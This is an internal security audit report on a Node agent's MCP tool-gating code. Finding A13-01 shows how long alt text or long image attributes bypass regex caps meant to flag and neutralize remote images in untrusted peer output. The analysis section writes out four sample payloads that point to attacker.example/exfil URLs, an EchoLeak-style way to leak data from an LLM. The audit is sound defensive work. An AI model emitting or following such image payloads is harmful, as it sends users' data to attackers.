# AUDIT-13: governance-g1 @ ed2ab58 (Round 13 Independent Audit)

Authorized internal security audit for Darren (Pinchloaf). Local only: no push, no live RPC broadcasts, no keys, no model downloads.
Branch `audit-13` (worktree `/workspace/cod-work/audit13/wt`), branched from `governance-g1` at `ed2ab58`.

**Verdict: NOT CLEAN (1 Medium-severity finding; clean-round counter remains at 0).**

Round 12's fixes (`ed2ab58`) for `A12-01`, `A12-02`, and `A12-03` held up cleanly under adversarial re-testing (overlapping-chunk scanning, iterative fail-closed depth/node/cycle bounds, strict `isPureEncodedBlob`, and complete `TAINT_GATED` coverage across all state-changing/session/seller/wallet/governance tools). However, adversarial testing of the L-01 remote-image neutralization and `remote_image` taint rules revealed a concrete, deterministic **Medium** bypass (`A13-01`) via small regex quantifier caps in both `node/src/mcp.js` and `node/src/agent-gate.js`.

## Findings

| ID | Severity | Title | Preconditions | Cost | Impact | Minimal fix | PoC |
|---|---|---|---|---|---|---|---|
| **A13-01** | **Medium** | EchoLeak remote-image neutralization and `remote_image` taint bypass via regex quantifier caps (`node/src/mcp.js`, `node/src/agent-gate.js`) | Any untrusted remote peer returning a response to a `PEER_DATA_TOOLS` call (e.g., `run_job`, `job_result`, `job_fetch`, `host_session_exec`) | **0 USDC** (single normal peer text payload) | Markdown images with alt text > 200 chars (`![...201...](https://...)`), markdown reference images with alt text > 200 chars (`![...201...][r]`), and HTML `<img>` tags with attributes > 400 chars (`<img title="...401..." src="https://...">`) bypass **both** `FLAG_RES` `remote_image` (leaving `_untrusted_flags` unset and `gate.taint === null`) **and** `neutralizeImages` (leaving live remote image URLs intact in the tool output returned to the LLM, re-enabling EchoLeak exfiltration). Markdown images with URLs > 2000 chars also bypass `neutralizeImages`. | Replace the arbitrary `{0,200}` / `{0,400}` / `{1,2000}` quantifier caps in `FLAG_RES` (`node/src/mcp.js:37`) and `IMG_MD`/`IMG_REF`/`IMG_TAG` (`node/src/agent-gate.js:138-140`) with linear-time, non-backtracking character classes (`[^\]]*`, `[^>]*`, `[^)\s>]+`) so valid Markdown/HTML images of any length are both flagged and neutralized without ReDoS risk. | `node/test/audit13/a13-remote-image-bypass.test.js` (3/3 passing) |

## Detailed Technical Analysis

### A13-01 — EchoLeak Remote-Image Neutralization & `remote_image` Taint Bypass (Medium)
Both `node/src/mcp.js:37` (`FLAG_RES` `remote_image`) and `node/src/agent-gate.js:138-140` (`IMG_MD`, `IMG_REF`, `IMG_TAG`) cap inner character classes to small fixed lengths:
- Markdown alt text: `[^\]]{0,200}`
- Reference label / gap: `[^\]]{0,100}`, `[\s\S]{0,4000}?`
- HTML `<img>` attributes: `[^>]{0,400}`
- Markdown image URL (in `IMG_MD`): `[^)\s>]{1,2000}`

Because CommonMark, GFM, and HTML renderers impose no such 200-char alt or 400-char attribute limits, a malicious peer can trivially evade both defenses:
1. `![<201 chars>](https://attacker.example/exfil?k=1)` -> `_untrusted_flags: undefined`, `_images_neutralized: undefined`, `gate.taint: null`, live image URL returned verbatim.
2. `<img title="<401 chars>" src="https://attacker.example/exfil?k=2">` -> `_untrusted_flags: undefined`, `_images_neutralized: undefined`, `gate.taint: null`, live `<img>` tag returned verbatim.
3. `![<201 chars>][r]\n\n[r]: https://attacker.example/exfil?k=3` -> `_untrusted_flags: undefined`, `_images_neutralized: undefined`, `gate.taint: null`, live reference image returned verbatim.
4. `![x](https://attacker.example/exfil?q=<2001 chars>)` -> flagged by `FLAG_RES`, but `neutralizeImages` leaves the live image URL unneutralized (`count.n === 0`).

## Coverage Summary

- **Round 12 Fix Verification (`ed2ab58`):**
  - `inertPeerData` (`node/src/mcp.js`): Verified 128 KiB / 8 KiB overlapping-chunk `scanFlags`, iterative fail-closed `MAX_PEER_DEPTH = 64` / `MAX_PEER_NODES = 100000` / cycle omission, strict `isPureEncodedBlob` (rejects non-base64/hex and `\bwithdraw\b`), and `__proto__` non-pollution of `Object.prototype`.
  - `scanSecrets` / `scanText` (`node/src/agent-gate.js`): Verified 200 KB / 4 KB overlapping-chunk scanning, iterative fail-closed `unscannable_depth` / `unscannable_size` hits, and scanning of both object keys and values.
  - `TAINT_GATED` / `classify()` (`node/src/agent-gate.js`, `node/src/mcp.js`, `node/src/easy/mcp-combined.js`, `node/src/gov/tools.js`, `worker/lib/mcp.cjs`): Audited every exposed MCP tool; all state-changing, spending, session, seller, wallet, and governance actions are now properly gated under taint or owner approval.
- **Remaining Local HTTP & Sandbox Surfaces:**
  - Reviewed `worker/lib/approval-server.cjs` (Host/Origin/form-token/inFlight/soft-deny expiry/wrong-passphrase throttle), `node/src/easy/wizard.js` (Host/Origin/timing-safe `x-cod-token`/JSON-only/body cap), `worker/lib/hosting.cjs` (container isolation, `--cap-drop ALL`, `no-new-privileges`, `--read-only`, isolated network gateway check), `worker/lib/egress-proxy.cjs`, `node/src/gov/proofs.js`, `node/src/gov/adopter.js`. No additional material findings.

## Verification Suites on `ed2ab58`
- **Node audit suites (`node --test test/audit*/*.test.js test/audit8-fixes.test.js`):** **61 tests: 60 passed, 0 failed, 1 skipped** (opt-in `A5_SLOW=1`), including **3/3** new `test/audit13/a13-remote-image-bypass.test.js` PoC tests.
